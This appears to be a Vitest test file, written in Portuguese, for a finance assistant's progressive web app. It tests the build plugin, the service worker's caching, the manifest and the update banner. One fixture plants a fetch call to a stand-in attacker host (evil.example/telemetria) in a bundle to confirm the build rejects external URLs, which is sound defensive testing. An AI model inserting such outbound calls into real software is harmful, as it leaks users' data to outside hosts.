import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { QueryClient } from "@tanstack/react-query";
import { act, fireEvent, render, screen } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  ehReservado,
  listarShell,
  MODELO_SW,
  montarServiceWorker,
  pwa,
  urlsExternas,
  versaoDoShell,
} from "../../pwa/plugin";
import { App } from "../../src/ui/app/App";
import { aplicarCorDaBarra, COR_DA_BARRA } from "../../src/ui/app/cor-da-barra";
import { type ControladorPwa, iniciarServiceWorker } from "../../src/ui/app/pwa";
import { violacoesAxe } from "./axe";
import { clienteComSessao } from "./cliente-teste";

const RAIZ_FRONTEND = resolve(__dirname, "../..");

describe("plugin de build do PWA (pwa/plugin.ts)", () => {
  it("identifica prefixos reservados da API sem depender de caixa", () => {
    expect(ehReservado("/api")).toBe(true);
    expect(ehReservado("/api/v1/transacoes")).toBe(true);
    expect(ehReservado("/API/V1/SAUDE")).toBe(true);
    expect(ehReservado("/docs")).toBe(true);
    expect(ehReservado("/docs/oauth2-redirect")).toBe(true);
    expect(ehReservado("/redoc")).toBe(true);
    expect(ehReservado("/openapi.json")).toBe(true);

    expect(ehReservado("/")).toBe(false);
    expect(ehReservado("/index.html")).toBe(false);
    expect(ehReservado("/assets/app.js")).toBe(false);
    expect(ehReservado("/apiario.svg")).toBe(false);
  });

  it("lista o shell ordenado, ignora sw.js/.map e rejeita rotas da API ou sem index.html", () => {
    expect(
      listarShell([
        "assets\\index-abc.js",
        "index.html",
        "sw.js",
        "assets/index-abc.js.map",
        "manifest.webmanifest",
      ]),
    ).toEqual(["/assets/index-abc.js", "/index.html", "/manifest.webmanifest"]);

    expect(() => listarShell(["index.html", "api/v1/saude"])).toThrow(/nao pode ter rota da API/);
    expect(() => listarShell(["assets/app.js"])).toThrow(/precisa do \/index\.html/);
  });

  it("gera versao deterministica de 16 hex que muda quando qualquer byte ou nome muda", () => {
    const a = new TextEncoder().encode("conteudo-a");
    const b = new TextEncoder().encode("conteudo-b");
    const v1 = versaoDoShell([
      ["/index.html", a],
      ["/assets/x.js", b],
    ]);
    const vMesmaOrdemInvertida = versaoDoShell([
      ["/assets/x.js", b],
      ["/index.html", a],
    ]);
    const vByteDiferente = versaoDoShell([
      ["/index.html", a],
      ["/assets/x.js", new TextEncoder().encode("conteudo-c")],
    ]);
    const vNomeDiferente = versaoDoShell([
      ["/index.html", a],
      ["/assets/y.js", b],
    ]);

    expect(v1).toMatch(/^[0-9a-f]{16}$/);
    expect(v1).toBe(vMesmaOrdemInvertida);
    expect(v1).not.toBe(vByteDiferente);
    expect(v1).not.toBe(vNomeDiferente);
  });

  it("monta sw.js substituindo VERSAO e SHELL e recusa modelo ou versao invalidos", () => {
    const modelo = readFileSync(MODELO_SW, "utf8");
    const pronto = montarServiceWorker(modelo, "0123abcdef456789", ["/index.html", "/a.js"]);
    expect(pronto).toContain('const VERSAO = "0123abcdef456789";');
    expect(pronto).toContain('const SHELL = ["/index.html","/a.js"];');

    expect(() => montarServiceWorker("sem marcadores", "abc", ["/index.html"])).toThrow(
      /nao encontradas/,
    );
    expect(() => montarServiceWorker(modelo, "Invalida!", ["/index.html"])).toThrow(
      /versao invalida/,
    );
  });

  it("bloqueia URLs externas (RNF-01) e aceita apenas namespaces/erros da whitelist", () => {
    const limpo = [
      '<svg xmlns="http://www.w3.org/2000/svg">',
      '"http://localhost"',
      '"https://react.dev/errors/418"',
      '"https://reactrouter.com/en/main/routers/picking-a-router"',
    ].join("\n");
    expect(urlsExternas(limpo)).toEqual([]);

    const vazamento = [
      limpo,
      '"https://fonts.googleapis.com/css2?family=Inter"',
      '"https://www.google-analytics.com/collect"',
    ].join("\n");
    expect(urlsExternas(vazamento)).toEqual([
      "https://fonts.googleapis.com/css2?family=Inter",
      "https://www.google-analytics.com/collect",
    ]);
  });

  it("closeBundle grava dist/sw.js e falha se houver URL externa ou estourar orcamento", () => {
    const temp = mkdtempSync(join(tmpdir(), "assistente-pwa-test-"));
    try {
      mkdirSync(join(temp, "assets"), { recursive: true });
      writeFileSync(join(temp, "index.html"), "<!doctype html><title>Teste</title>");
      writeFileSync(join(temp, "assets", "app.js"), "const x = 1;");

      const instancia = pwa({ limiteKb: 180, jsInicialBytes: () => 10 * 1024 });
      const resolverCfg = instancia.configResolved as (cfg: {
        root: string;
        build: { outDir: string };
      }) => void;
      resolverCfg({ root: temp, build: { outDir: "." } });

      const fechar = (instancia.closeBundle as { handler: () => void }).handler;
      const escritaStdout = vi.spyOn(process.stdout, "write").mockImplementation(() => true);
      try {
        fechar();

        const swGerado = readFileSync(join(temp, "sw.js"), "utf8");
        expect(swGerado).toContain('"/assets/app.js"');
        expect(swGerado).toContain('"/index.html"');

        const estourado = pwa({ limiteKb: 5, jsInicialBytes: () => 10 * 1024 });
        (estourado.configResolved as (cfg: { root: string; build: { outDir: string } }) => void)({
          root: temp,
          build: { outDir: "." },
        });
        expect(() => (estourado.closeBundle as { handler: () => void }).handler()).toThrow(
          /passou do orcamento/,
        );

        writeFileSync(join(temp, "assets", "app.js"), 'fetch("https://evil.example/telemetria")');
        expect(() => fechar()).toThrow(/URL externa no pacote/);
      } finally {
        escritaStdout.mockRestore();
      }
    } finally {
      rmSync(temp, { recursive: true, force: true });
    }
  });
});

describe("service worker (pwa/sw.js — RF-08 e RNF-01)", () => {
  function criarAmbienteSw(versao = "v1teste", shell = ["/index.html", "/assets/app.js"]) {
    const codigo = montarServiceWorker(readFileSync(MODELO_SW, "utf8"), versao, shell);
    const ouvintes = new Map<string, (ev: Record<string, unknown>) => void>();
    const armazem = new Map<string, Map<string, Response>>();
    const abrirCache = vi.fn(async (nome: string) => {
      let c = armazem.get(nome);
      if (c === undefined) {
        c = new Map<string, Response>();
        armazem.set(nome, c);
      }
      const mapa = c;
      return {
        addAll: vi.fn(async (pedidos: Request[]) => {
          for (const p of pedidos) {
            expect(p.cache).toBe("reload");
            const u = new URL(p.url);
            mapa.set(u.pathname, new Response(`cache:${u.pathname}`, { status: 200 }));
          }
        }),
        match: vi.fn(async (chave: string | Request) => {
          const caminho = typeof chave === "string" ? chave : new URL(chave.url).pathname;
          return mapa.get(caminho);
        }),
      };
    });

    const cachesFalso = {
      open: abrirCache,
      keys: vi.fn(async () => [...armazem.keys()]),
      delete: vi.fn(async (nome: string) => armazem.delete(nome)),
    };
    const skipWaiting = vi.fn();
    const claim = vi.fn(async () => undefined);
    const escopoSelf = {
      location: new URL("http://127.0.0.1:8000/sw.js"),
      clients: { claim },
      skipWaiting,
      addEventListener: (tipo: string, fn: (ev: Record<string, unknown>) => void) => {
        ouvintes.set(tipo, fn);
      },
    };
    const rede = vi.fn<(entrada: Request) => Promise<Response>>();
    // No navegador, `new Request("/index.html")` resolve contra `self.location`; no Node precisa da base.
    class RequestDoSw extends Request {
      constructor(entrada: RequestInfo | URL, init?: RequestInit) {
        super(
          typeof entrada === "string" ? new URL(entrada, escopoSelf.location).href : entrada,
          init,
        );
      }
    }

    new Function("self", "caches", "fetch", "Request", "Response", "URL", codigo)(
      escopoSelf,
      cachesFalso,
      rede,
      RequestDoSw,
      Response,
      URL,
    );

    return { ouvintes, armazem, cachesFalso, skipWaiting, claim, rede };
  }

  it("instala o shell com cache reload, limpa versoes antigas no activate e nunca guarda /api", async () => {
    const sw = criarAmbienteSw("v2nova", ["/index.html", "/assets/app.js"]);
    sw.armazem.set("assistente-shell-v1velha", new Map());
    sw.armazem.set("outro-cache", new Map());

    let promessaInstall: Promise<unknown> | undefined;
    sw.ouvintes.get("install")?.({
      waitUntil: (p: Promise<unknown>) => {
        promessaInstall = p;
      },
    });
    await promessaInstall;
    expect([...(sw.armazem.get("assistente-shell-v2nova")?.keys() ?? [])]).toEqual([
      "/index.html",
      "/assets/app.js",
    ]);

    let promessaActivate: Promise<unknown> | undefined;
    sw.ouvintes.get("activate")?.({
      waitUntil: (p: Promise<unknown>) => {
        promessaActivate = p;
      },
    });
    await promessaActivate;
    expect(sw.armazem.has("assistente-shell-v1velha")).toBe(false);
    expect(sw.armazem.has("assistente-shell-v2nova")).toBe(true);
    expect(sw.armazem.has("outro-cache")).toBe(true);
    expect(sw.claim).toHaveBeenCalledOnce();
  });

  it("mantem /api/*, /docs, metodos nao-GET e outros hosts em NetworkOnly estrito", () => {
    const sw = criarAmbienteSw();
    const casosNetworkOnly = [
      new Request("http://127.0.0.1:8000/api/v1/transacoes"),
      new Request("http://127.0.0.1:8000/API/v1/resumo?mes=2026-11"),
      new Request("http://127.0.0.1:8000/docs"),
      new Request("http://127.0.0.1:8000/openapi.json"),
      new Request("http://127.0.0.1:8000/index.html", { method: "POST" }),
      new Request("https://outro.exemplo/assets/app.js"),
    ];

    for (const pedido of casosNetworkOnly) {
      const respondWith = vi.fn();
      sw.ouvintes.get("fetch")?.({ request: pedido, respondWith });
      expect(respondWith).not.toHaveBeenCalled();
    }
    expect(sw.cachesFalso.open).not.toHaveBeenCalled();
  });

  it("navegacao usa rede primeiro e cai para /index.html do cache quando offline", async () => {
    const sw = criarAmbienteSw();
    let instalacao: Promise<unknown> | undefined;
    sw.ouvintes.get("install")?.({
      waitUntil: (p: Promise<unknown>) => {
        instalacao = p;
      },
    });
    await instalacao;

    // Online: usa resposta fresca da rede
    sw.rede.mockResolvedValueOnce(new Response("fresco", { status: 200 }));
    let respostaOnline: Promise<Response> | undefined;
    sw.ouvintes.get("fetch")?.({
      request: { url: "http://127.0.0.1:8000/transacoes", method: "GET", mode: "navigate" },
      respondWith: (p: Promise<Response>) => {
        respostaOnline = p;
      },
    });
    expect(await (await respostaOnline)?.text()).toBe("fresco");

    // Offline: rede falha -> entrega /index.html do shell
    sw.rede.mockRejectedValueOnce(new TypeError("Failed to fetch"));
    let respostaOffline: Promise<Response> | undefined;
    sw.ouvintes.get("fetch")?.({
      request: { url: "http://127.0.0.1:8000/transacoes", method: "GET", mode: "navigate" },
      respondWith: (p: Promise<Response>) => {
        respostaOffline = p;
      },
    });
    expect(await (await respostaOffline)?.text()).toBe("cache:/index.html");

    // Ativo do shell: responde do cache por url.pathname mesmo com query string
    let respostaAtivo: Promise<Response> | undefined;
    sw.ouvintes.get("fetch")?.({
      request: new Request("http://127.0.0.1:8000/assets/app.js?v=123"),
      respondWith: (p: Promise<Response>) => {
        respostaAtivo = p;
      },
    });
    expect(await (await respostaAtivo)?.text()).toBe("cache:/assets/app.js");

    // Mensagem "atualizar" aciona skipWaiting
    sw.ouvintes.get("message")?.({ data: "ignorar" });
    expect(sw.skipWaiting).not.toHaveBeenCalled();
    sw.ouvintes.get("message")?.({ data: "atualizar" });
    expect(sw.skipWaiting).toHaveBeenCalledOnce();
  });
});

describe("manifesto, icones e sincronia de theme-color", () => {
  it("mantem COR_DA_BARRA, temas.css, tema-inicial.js e manifest.webmanifest sincronizados", () => {
    const css = readFileSync(resolve(RAIZ_FRONTEND, "src/estilo/temas.css"), "utf8");
    const temaInicial = readFileSync(resolve(RAIZ_FRONTEND, "public/tema-inicial.js"), "utf8");
    const manifesto = JSON.parse(
      readFileSync(resolve(RAIZ_FRONTEND, "public/manifest.webmanifest"), "utf8"),
    ) as {
      name: string;
      short_name: string;
      start_url: string;
      scope: string;
      display: string;
      lang: string;
      theme_color: string;
      background_color: string;
      icons: Array<{ src: string; sizes: string; type: string; purpose: string }>;
    };

    const extrairFundo = (bloco: RegExp) => bloco.exec(css)?.[1];
    expect(extrairFundo(/\[data-tema="claro"\]\s*\{[\s\S]*?--cor-fundo:\s*(#[0-9a-f]{6})/i)).toBe(
      COR_DA_BARRA.claro,
    );
    expect(extrairFundo(/\[data-tema="escuro"\]\s*\{[\s\S]*?--cor-fundo:\s*(#[0-9a-f]{6})/i)).toBe(
      COR_DA_BARRA.escuro,
    );
    expect(extrairFundo(/\[data-tema="bege"\]\s*\{[\s\S]*?--cor-fundo:\s*(#[0-9a-f]{6})/i)).toBe(
      COR_DA_BARRA.bege,
    );

    expect(temaInicial).toContain(`claro: "${COR_DA_BARRA.claro}"`);
    expect(temaInicial).toContain(`escuro: "${COR_DA_BARRA.escuro}"`);
    expect(temaInicial).toContain(`bege: "${COR_DA_BARRA.bege}"`);

    expect(manifesto.display).toBe("standalone");
    expect(manifesto.start_url).toBe("/");
    expect(manifesto.scope).toBe("/");
    expect(manifesto.lang).toBe("pt-BR");
    expect(manifesto.theme_color).toBe(COR_DA_BARRA.claro);
    expect(manifesto.background_color).toBe(COR_DA_BARRA.claro);
    expect(manifesto.icons).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ sizes: "192x192", type: "image/png", purpose: "any" }),
        expect.objectContaining({ sizes: "512x512", type: "image/png", purpose: "any" }),
        expect.objectContaining({ sizes: "512x512", type: "image/png", purpose: "maskable" }),
      ]),
    );
  });

  it("aplicarCorDaBarra atualiza as tags meta theme-color em todos os modos", () => {
    const doc = document.implementation.createHTMLDocument("teste");
    const mClaro = doc.createElement("meta");
    mClaro.name = "theme-color";
    mClaro.media = "(prefers-color-scheme: light)";
    const mEscuro = doc.createElement("meta");
    mEscuro.name = "theme-color";
    mEscuro.media = "(prefers-color-scheme: dark)";
    doc.head.append(mClaro, mEscuro);

    aplicarCorDaBarra("bege", doc);
    expect([mClaro.content, mEscuro.content]).toEqual([COR_DA_BARRA.bege, COR_DA_BARRA.bege]);

    aplicarCorDaBarra("sistema", doc);
    expect([mClaro.content, mEscuro.content]).toEqual([COR_DA_BARRA.claro, COR_DA_BARRA.escuro]);
  });

  it("icones versionados em public/icones batem byte a byte com gerar-icones.mjs --check", () => {
    execFileSync(process.execPath, [resolve(RAIZ_FRONTEND, "scripts/gerar-icones.mjs"), "--check"]);
    const svg = readFileSync(resolve(RAIZ_FRONTEND, "public/icones/icone.svg"), "utf8");
    expect(svg).toContain('role="img"');
    expect(svg).toContain("<title>Assistente financeiro</title>");
  });
});

describe("registro do Service Worker e banner de atualizacao na Casca", () => {
  beforeEach(() => {
    document.documentElement.lang = "pt-BR";
    document.title = "Assistente financeiro";
  });

  afterEach(() => {
    delete document.documentElement.dataset.tema;
    window.history.pushState({}, "", "/");
  });

  it("iniciarServiceWorker ignora 1a instalacao, anuncia atualizacao e recarrega uma unica vez", async () => {
    const listenersContainer = new Map<string, () => void>();
    const listenersSw = new Map<string, () => void>();
    const swNovo = {
      state: "installing",
      postMessage: vi.fn(),
      addEventListener: (ev: string, fn: () => void) => {
        listenersSw.set(ev, fn);
      },
    } as unknown as ServiceWorker;

    let resolverRegistro: ((reg: unknown) => void) | undefined;
    const container = {
      controller: {} as ServiceWorker,
      register: vi.fn(
        () =>
          new Promise((res) => {
            resolverRegistro = res;
          }),
      ),
      addEventListener: (ev: string, fn: () => void) => {
        listenersContainer.set(ev, fn);
      },
    } as unknown as ServiceWorkerContainer;

    const recarregar = vi.fn();
    const ctrl = iniciarServiceWorker({ container, recarregar });
    expect(ctrl.disponivel()).toBe(false);

    resolverRegistro?.({
      waiting: null,
      installing: swNovo,
      addEventListener: vi.fn(),
    });
    await Promise.resolve();

    (swNovo as { state: string }).state = "installed";
    listenersSw.get("statechange")?.();
    expect(ctrl.disponivel()).toBe(true);

    ctrl.atualizar();
    expect(swNovo.postMessage).toHaveBeenCalledWith("atualizar");
    listenersContainer.get("controllerchange")?.();
    listenersContainer.get("controllerchange")?.();
    expect(recarregar).toHaveBeenCalledOnce();

    // Se outra aba ativar o SW, limpa o estado aguardando
    (swNovo as { state: string }).state = "activated";
    listenersSw.get("statechange")?.();
    expect(ctrl.disponivel()).toBe(false);
  });

  it("exibe o banner de nova versao na Casca, permite dispensar/atualizar e passa no axe nos 3 temas", async () => {
    let disponivel = false;
    const ouvintes = new Set<() => void>();
    const atualizar = vi.fn();
    const pwaFalso: ControladorPwa = {
      disponivel: () => disponivel,
      assinar: (fn) => {
        ouvintes.add(fn);
        return () => {
          ouvintes.delete(fn);
        };
      },
      atualizar,
    };

    const consultas = new QueryClient({ defaultOptions: { queries: { retry: false } } });
    const { container } = render(
      <App cliente={clienteComSessao()} consultas={consultas} pwa={pwaFalso} />,
    );
    await screen.findByRole("heading", { level: 1, name: "Painel" });
    expect(screen.queryByText(/Nova versão disponível/)).toBeNull();

    act(() => {
      disponivel = true;
      for (const fn of ouvintes) {
        fn();
      }
    });
    expect(screen.getByText(/Nova versão disponível/)).toBeTruthy();

    for (const tema of ["claro", "escuro", "bege"] as const) {
      document.documentElement.dataset.tema = tema;
      expect(await violacoesAxe(container)).toEqual([]);
    }

    fireEvent.click(screen.getByRole("button", { name: "Atualizar agora" }));
    expect(atualizar).toHaveBeenCalledOnce();

    fireEvent.click(screen.getByRole("button", { name: "Dispensar aviso" }));
    expect(screen.queryByText(/Nova versão disponível/)).toBeNull();
    expect(document.activeElement?.id).toBe("conteudo");
  });
});
